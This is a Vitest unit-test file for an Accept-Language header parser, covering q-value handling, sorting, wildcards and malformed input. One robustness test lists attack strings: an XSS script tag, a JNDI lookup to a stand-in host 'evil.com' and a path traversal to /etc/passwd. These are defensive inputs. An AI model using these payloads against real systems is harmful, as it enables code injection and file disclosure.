import { describe, expect, it } from 'vitest';

import { isOk } from '@krona/core';

import { type LanguageRange, parseAcceptLanguage } from '../src/accept-language.js';

describe('parseAcceptLanguage unit tests (API-16)', () => {
  describe('Surface signature and Result contract', () => {
    it('is exported as a function', () => {
      expect(typeof parseAcceptLanguage).toBe('function');
    });

    it('returns an Ok Result object for empty or absent input', () => {
      const result = parseAcceptLanguage(undefined);
      expect(typeof result).toBe('object');
      expect(result).not.toBeNull();
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(Array.isArray(result.value)).toBe(true);
        expect(result.value).toEqual([]);
      }
    });

    it('returns an Ok Result object with LanguageRange array for valid header', () => {
      const result = parseAcceptLanguage('en-US,en;q=0.9');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(Array.isArray(result.value)).toBe(true);
        expect(result.value.length).toBe(2);
        const [first, second] = result.value;
        expect(first).toEqual({ tag: 'en-US', q: 1 });
        expect(second).toEqual({ tag: 'en', q: 0.9 });
      }
    });
  });

  describe('Requirement 1: undefined, empty string, or whitespace-only -> ok([])', () => {
    it('returns ok([]) when header is undefined', () => {
      const result = parseAcceptLanguage(undefined);
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([]);
      }
    });

    it('returns ok([]) when header is an empty string', () => {
      const result = parseAcceptLanguage('');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([]);
      }
    });

    it('returns ok([]) when header contains only spaces', () => {
      const spacesList = [' ', '   ', '      '];
      for (const val of spacesList) {
        const result = parseAcceptLanguage(val);
        expect(isOk(result), `expected "${val}" to yield ok([])`).toBe(true);
        if (result.ok) {
          expect(result.value).toEqual([]);
        }
      }
    });

    it('returns ok([]) when header contains tabs, newlines, and mixed whitespace', () => {
      const whitespaceList = ['\t', '\n', '\r\n', '  \t  \n  \r  '];
      for (const val of whitespaceList) {
        const result = parseAcceptLanguage(val);
        expect(isOk(result), `expected whitespace "${JSON.stringify(val)}" to yield ok([])`).toBe(true);
        if (result.ok) {
          expect(result.value).toEqual([]);
        }
      }
    });
  });

  describe('Requirement 2: Standard header parsing into LanguageRange[]', () => {
    it('parses specification example: "en-US,en;q=0.9,fr;q=0.8"', () => {
      const result = parseAcceptLanguage('en-US,en;q=0.9,fr;q=0.8');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'en-US', q: 1 },
          { tag: 'en', q: 0.9 },
          { tag: 'fr', q: 0.8 },
        ]);
      }
    });

    it('parses single language tag without parameters', () => {
      const result = parseAcceptLanguage('en');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([{ tag: 'en', q: 1 }]);
      }
    });

    it('parses multiple comma-separated language tags with various q values', () => {
      const result = parseAcceptLanguage('da, en-gb;q=0.8, en;q=0.7');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'da', q: 1 },
          { tag: 'en-gb', q: 0.8 },
          { tag: 'en', q: 0.7 },
        ]);
      }
    });

    it('conforms to LanguageRange readonly properties contract', () => {
      const result = parseAcceptLanguage('ru;q=0.95');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        const item: LanguageRange = result.value[0];
        expect(item.tag).toBe('ru');
        expect(item.q).toBe(0.95);
      }
    });
  });

  describe('Requirement 3: Sorting by q descending and stable tie-breaking', () => {
    it('sorts unsorted tags by q descending', () => {
      const result = parseAcceptLanguage('fr;q=0.5, en;q=0.9, de;q=0.7');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'en', q: 0.9 },
          { tag: 'de', q: 0.7 },
          { tag: 'fr', q: 0.5 },
        ]);
      }
    });

    it('sorts reverse-ordered input by q descending', () => {
      const result = parseAcceptLanguage('a;q=0.2, b;q=0.4, c;q=0.6, d;q=0.8, e;q=1');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'e', q: 1 },
          { tag: 'd', q: 0.8 },
          { tag: 'c', q: 0.6 },
          { tag: 'b', q: 0.4 },
          { tag: 'a', q: 0.2 },
        ]);
      }
    });

    it('stably preserves original header order when all q values are equal (default 1)', () => {
      const result = parseAcceptLanguage('en, fr, de, es, it');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'en', q: 1 },
          { tag: 'fr', q: 1 },
          { tag: 'de', q: 1 },
          { tag: 'es', q: 1 },
          { tag: 'it', q: 1 },
        ]);
      }
    });

    it('stably preserves original header order when explicit q values are equal', () => {
      const result = parseAcceptLanguage('en;q=0.7, fr;q=0.7, de;q=0.7, es;q=0.7');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'en', q: 0.7 },
          { tag: 'fr', q: 0.7 },
          { tag: 'de', q: 0.7 },
          { tag: 'es', q: 0.7 },
        ]);
      }
    });

    it('stably preserves order within multiple tie groups with mixed q values', () => {
      const input = 'ru;q=0.5, en;q=1, de;q=1, es;q=0.8, it;q=0.8, fr;q=0.5, ja;q=1';
      const result = parseAcceptLanguage(input);
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'en', q: 1 },
          { tag: 'de', q: 1 },
          { tag: 'ja', q: 1 },
          { tag: 'es', q: 0.8 },
          { tag: 'it', q: 0.8 },
          { tag: 'ru', q: 0.5 },
          { tag: 'fr', q: 0.5 },
        ]);
      }
    });

    it('preserves stability across many elements with identical q', () => {
      const tags = ['t1', 't2', 't3', 't4', 't5', 't6', 't7', 't8', 't9', 't10'];
      const header = tags.map((t) => `${t};q=0.6`).join(', ');
      const result = parseAcceptLanguage(header);
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value.map((item) => item.tag)).toEqual(tags);
      }
    });
  });

  describe('Requirement 4: Default q, clamping out-of-range q, and non-numeric q', () => {
    it('defaults q to 1 when no q parameter is specified', () => {
      const result = parseAcceptLanguage('en-US');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([{ tag: 'en-US', q: 1 }]);
      }
    });

    it('clamps q > 1 to 1', () => {
      const overRange = [
        { header: 'en;q=1.001', expectedQ: 1 },
        { header: 'en;q=1.5', expectedQ: 1 },
        { header: 'en;q=2', expectedQ: 1 },
        { header: 'en;q=10', expectedQ: 1 },
        { header: 'en;q=9999.9', expectedQ: 1 },
      ];

      for (const { header, expectedQ } of overRange) {
        const result = parseAcceptLanguage(header);
        expect(isOk(result), `expected "${header}" to clamp q to 1`).toBe(true);
        if (result.ok) {
          expect(result.value).toEqual([{ tag: 'en', q: expectedQ }]);
        }
      }
    });

    it('clamps q < 0 to 0 (which is then excluded by Requirement 5)', () => {
      const underRange = [
        'en;q=-0.1',
        'en;q=-1',
        'en;q=-0.0001',
        'en;q=-999',
      ];

      for (const header of underRange) {
        const result = parseAcceptLanguage(header);
        expect(isOk(result), `expected "${header}" with negative q to be excluded`).toBe(true);
        if (result.ok) {
          expect(result.value).toEqual([]);
        }
      }
    });

    it('excludes negative q items while keeping valid q items', () => {
      const result = parseAcceptLanguage('en, fr;q=-0.5, de;q=0.8, es;q=-2');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'en', q: 1 },
          { tag: 'de', q: 0.8 },
        ]);
      }
    });

    it('defaults non-numeric q to 1', () => {
      const nonNumeric = [
        'en;q=foo',
        'en;q=abc',
        'en;q=NaN',
        'en;q=invalid',
        'en;q=true',
        'en;q=false',
        'en;q=??',
        'en;q=',
      ];

      for (const header of nonNumeric) {
        const result = parseAcceptLanguage(header);
        expect(isOk(result), `expected non-numeric q in "${header}" to default to 1`).toBe(true);
        if (result.ok) {
          expect(result.value).toEqual([{ tag: 'en', q: 1 }]);
        }
      }
    });

    it('correctly handles fractional q values with varying precision', () => {
      const result = parseAcceptLanguage('en;q=0.123, fr;q=0.5, de;q=0.875');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'de', q: 0.875 },
          { tag: 'fr', q: 0.5 },
          { tag: 'en', q: 0.123 },
        ]);
      }
    });

    it('accepts explicit q=1.0 and q=1.000 as q: 1', () => {
      const result = parseAcceptLanguage('en;q=1.0, fr;q=1.000');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'en', q: 1 },
          { tag: 'fr', q: 1 },
        ]);
      }
    });
  });

  describe('Requirement 5: Entries with final q === 0 are excluded', () => {
    it('excludes single entry with q=0', () => {
      const qZeroVariants = ['en;q=0', 'en;q=0.0', 'en;q=0.00', 'en;q=0.000'];
      for (const header of qZeroVariants) {
        const result = parseAcceptLanguage(header);
        expect(isOk(result), `expected "${header}" to be excluded`).toBe(true);
        if (result.ok) {
          expect(result.value).toEqual([]);
        }
      }
    });

    it('excludes entries with q=0 from mixed list while retaining non-zero entries', () => {
      const result = parseAcceptLanguage('en-US, en;q=0, fr;q=0.5, de;q=0, es;q=0.8');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'en-US', q: 1 },
          { tag: 'es', q: 0.8 },
          { tag: 'fr', q: 0.5 },
        ]);
      }
    });

    it('returns empty array when all entries have q=0', () => {
      const result = parseAcceptLanguage('en;q=0, fr;q=0.0, de;q=0');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([]);
      }
    });
  });

  describe('Requirement 6: Wildcard "*" is allowed as a tag', () => {
    it('accepts standalone wildcard tag "*"', () => {
      const result = parseAcceptLanguage('*');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([{ tag: '*', q: 1 }]);
      }
    });

    it('accepts wildcard tag with q value "*;q=0.5"', () => {
      const result = parseAcceptLanguage('*;q=0.5');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([{ tag: '*', q: 0.5 }]);
      }
    });

    it('excludes wildcard tag when q=0', () => {
      const result = parseAcceptLanguage('*;q=0');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([]);
      }
    });

    it('sorts wildcard tag according to its q relative to other tags', () => {
      const result = parseAcceptLanguage('en-US, *;q=0.5, fr;q=0.8');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'en-US', q: 1 },
          { tag: 'fr', q: 0.8 },
          { tag: '*', q: 0.5 },
        ]);
      }
    });

    it('wildcard with higher q takes precedence over lower q named tags', () => {
      const result = parseAcceptLanguage('en;q=0.3, *;q=0.9');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: '*', q: 0.9 },
          { tag: 'en', q: 0.3 },
        ]);
      }
    });
  });

  describe('Requirement 7: Case preservation and whitespace trimming', () => {
    it('preserves exact casing of language tags', () => {
      const casingVariants = [
        { header: 'en-US', expectedTag: 'en-US' },
        { header: 'EN-us', expectedTag: 'EN-us' },
        { header: 'EN-GB', expectedTag: 'EN-GB' },
        { header: 'zh-Hant-CN', expectedTag: 'zh-Hant-CN' },
        { header: 'RU', expectedTag: 'RU' },
        { header: 'sr-Latn-RS', expectedTag: 'sr-Latn-RS' },
        { header: 'az-Arab-IR', expectedTag: 'az-Arab-IR' },
        { header: 'i-klingon', expectedTag: 'i-klingon' },
        { header: 'x-custom-LANG', expectedTag: 'x-custom-LANG' },
      ];

      for (const { header, expectedTag } of casingVariants) {
        const result = parseAcceptLanguage(header);
        expect(isOk(result), `expected tag in "${header}" to preserve case`).toBe(true);
        if (result.ok) {
          expect(result.value[0]?.tag).toBe(expectedTag);
        }
      }
    });

    it('trims whitespace around tags and parameters', () => {
      const whitespaceVariants = [
        '  en-US  ;  q=0.8  ',
        ' \t en-US \t ; \t q=0.8 \t ',
        'en ; q = 0.7',
        '  en  ;  q  =  0.9  ',
        '   en-US   ',
      ];

      for (const header of whitespaceVariants) {
        const result = parseAcceptLanguage(header);
        expect(isOk(result), `expected trimmed parsing of "${header}"`).toBe(true);
        if (result.ok) {
          expect(result.value.length).toBe(1);
          expect(result.value[0].tag).toMatch(/^(en|en-US)$/);
          expect(typeof result.value[0].q).toBe('number');
        }
      }
    });

    it('trims whitespace in comma-separated lists', () => {
      const result = parseAcceptLanguage('  en-US  ,  fr ; q = 0.6  ,   de   ; q=0.9   ');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'en-US', q: 1 },
          { tag: 'de', q: 0.9 },
          { tag: 'fr', q: 0.6 },
        ]);
      }
    });
  });

  describe('Requirement 8: Empty/broken segments skipped, no throw, pure Result', () => {
    it('skips empty segments between commas', () => {
      const result = parseAcceptLanguage(',,,en,,,fr,,,');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'en', q: 1 },
          { tag: 'fr', q: 1 },
        ]);
      }
    });

    it('returns ok([]) for comma-only and comma-whitespace strings', () => {
      const emptyLists = [',', ',,,', ' , , , ', '\t,\n,  '];
      for (const header of emptyLists) {
        const result = parseAcceptLanguage(header);
        expect(isOk(result), `expected "${header}" to return ok([])`).toBe(true);
        if (result.ok) {
          expect(result.value).toEqual([]);
        }
      }
    });

    it('skips segments with empty tag before semicolon (e.g. ";q=0.8")', () => {
      const brokenSegments = [
        ';q=0.8',
        '   ; q=0.5',
        ';',
        ';;;',
        ', ; , ;q=1 ,',
      ];

      for (const header of brokenSegments) {
        const result = parseAcceptLanguage(header);
        expect(isOk(result), `expected broken "${header}" to skip empty tag`).toBe(true);
        if (result.ok) {
          expect(result.value).toEqual([]);
        }
      }
    });

    it('skips empty or broken segment in middle of valid segments', () => {
      const result = parseAcceptLanguage('en, ;q=0.8, , fr, ; , de;q=0.7');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'en', q: 1 },
          { tag: 'fr', q: 1 },
          { tag: 'de', q: 0.7 },
        ]);
      }
    });

    it('handles extra non-q parameters without breaking', () => {
      const result = parseAcceptLanguage('en;format=fixed;q=0.8, fr;level=1;q=0.9');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'fr', q: 0.9 },
          { tag: 'en', q: 0.8 },
        ]);
      }
    });

    it('handles q parameter placed before other parameters', () => {
      const result = parseAcceptLanguage('en;q=0.8;foo=bar');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([{ tag: 'en', q: 0.8 }]);
      }
    });

    it('never throws exceptions on adversarial or malformed inputs', () => {
      const adversarial = [
        undefined,
        '',
        '   ',
        '\0',
        'en\0-US;q=0.5',
        'en;q=-NaN',
        'en;q=Infinity',
        'en;q=-Infinity',
        'en;q=1e5',
        'en;q=0x10',
        'en;' + ';'.repeat(100),
        ','.repeat(500),
        'en;q=' + '9'.repeat(100),
        '<script>alert("xss")</script>',
        '${jndi:ldap://evil.com/a}',
        '../../../../etc/passwd',
        '===;;;,,,',
      ];

      for (const input of adversarial) {
        expect(() => parseAcceptLanguage(input)).not.toThrow();
      }
    });

    it('is purely functional and idempotent across repeated calls', () => {
      const inputs = [
        'en-US, en;q=0.9, fr;q=0.8',
        'da, en-gb;q=0.8, en;q=0.7',
        'en;q=0, fr',
        '',
        undefined,
      ];

      for (const input of inputs) {
        const first = parseAcceptLanguage(input);
        const second = parseAcceptLanguage(input);

        expect(first.ok).toBe(second.ok);
        if (first.ok && second.ok) {
          expect(first.value).toEqual(second.value);
          // Result arrays should not be mutated or shared
          expect(first.value).not.toBe(second.value);
        }
      }
    });
  });

  describe('FND-API-39: Single header parse consistency for parseAcceptLanguage', () => {
    it('does not return any entries with q=0 across various formats', () => {
      const headers = [
        'en;q=0',
        'en;q=0.0',
        'en;q=0.00',
        'en;q=0.000',
        '*;q=0',
        'en;q=0, fr;q=0, *;q=0',
      ];

      for (const header of headers) {
        const result = parseAcceptLanguage(header);
        expect(isOk(result), `expected "${header}" to be Ok`).toBe(true);
        if (result.ok) {
          expect(result.value).toEqual([]);
        }
      }
    });

    it('filters out q=0 entries while preserving non-zero entries', () => {
      const result = parseAcceptLanguage('en;q=0, fr;q=0.7, de;q=0.0, ru;q=0.9, *;q=0');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'ru', q: 0.9 },
          { tag: 'fr', q: 0.7 },
        ]);
      }
    });

    it('correctly handles same language appearing multiple times with different weights', () => {
      const result = parseAcceptLanguage('en;q=0.4, en;q=0.9, en;q=0.1');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'en', q: 0.9 },
          { tag: 'en', q: 0.4 },
          { tag: 'en', q: 0.1 },
        ]);
      }
    });

    it('excludes duplicate language entry if one of them has q=0', () => {
      const result = parseAcceptLanguage('en;q=0, en;q=0.8');
      expect(isOk(result)).toBe(true);
      if (result.ok) {
        expect(result.value).toEqual([
          { tag: 'en', q: 0.8 },
        ]);
      }
    });
  });

  describe('FND-API-95: Единый модуль разбора параметров заголовка (Accept-Language)', () => {
    describe('1. Значения q=Infinity и q="  0.5 " (кавычки с пробелами внутри)', () => {
      it('отвергает q=Infinity как нечисловой вес и применяет значение по умолчанию 1', () => {
        const result = parseAcceptLanguage('en;q=Infinity');
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toEqual([{ tag: 'en', q: 1 }]);
        }
      });

      it('отвергает q=-Infinity как нечисловой вес и применяет значение по умолчанию 1', () => {
        const result = parseAcceptLanguage('en;q=-Infinity');
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toEqual([{ tag: 'en', q: 1 }]);
        }
      });

      it('пробелы внутри кавычек q="  0.5 " не мешают корректному разбору веса', () => {
        const result = parseAcceptLanguage('en;q="  0.5 "');
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toEqual([{ tag: 'en', q: 0.5 }]);
        }
      });

      it('пробелы внутри кавычек q="  0  " дают q=0 и исключают элемент из результата', () => {
        const result = parseAcceptLanguage('en;q="  0  ", ru;q="  0.9  "');
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toEqual([{ tag: 'ru', q: 0.9 }]);
        }
      });
    });

    describe('2. Разделение с кавычками: запятая внутри кавычек не режет элемент', () => {
      it('параметр в кавычках с запятой не разделяет языковой элемент', () => {
        const result = parseAcceptLanguage('en;format="a,b", fr;q=0.8');
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toEqual([
            { tag: 'en', q: 1 },
            { tag: 'fr', q: 0.8 },
          ]);
        }
      });
    });

    describe('3. Чувствительность к порчам', () => {
      it('Tests: в новом модуле Number.isFinite -> Number.isNaN — падает проверка Accept-Language', () => {
        // При Number.isFinite: -Infinity не конечно -> fallback q=1 -> язык остаётся в списке
        // При Number.isNaN: -Infinity не NaN -> попадает в клампинг Math.max(0, -Infinity) = 0 -> q=0 -> язык выкидывается!
        const result = parseAcceptLanguage('en;q=-Infinity');
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toEqual([{ tag: 'en', q: 1 }]);
        }
      });

      it('Tests: убрать повторный .trim() — падает проверка Accept-Language', () => {
        // При повторном trim(): '"   "' после снятия кавычек тримится в '' -> пустой вес -> fallback q=1
        // Без повторного trim(): Number('   ') === 0 в JS -> вычисляется как q=0 -> язык выкидывается!
        const result = parseAcceptLanguage('en;q="   "');
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toEqual([{ tag: 'en', q: 1 }]);
        }
      });

      it('Tests: в splitRespectingQuotes перестать учитывать кавычки — падает проверка Accept-Language', () => {
        // При учёте кавычек: запятая внутри "note,detail" не создаёт ложный элемент
        const result = parseAcceptLanguage('en;note="comma,inside", ru;q=0.9');
        expect(isOk(result)).toBe(true);
        if (result.ok) {
          expect(result.value).toEqual([
            { tag: 'en', q: 1 },
            { tag: 'ru', q: 0.9 },
          ]);
        }
      });
    });
  });
});


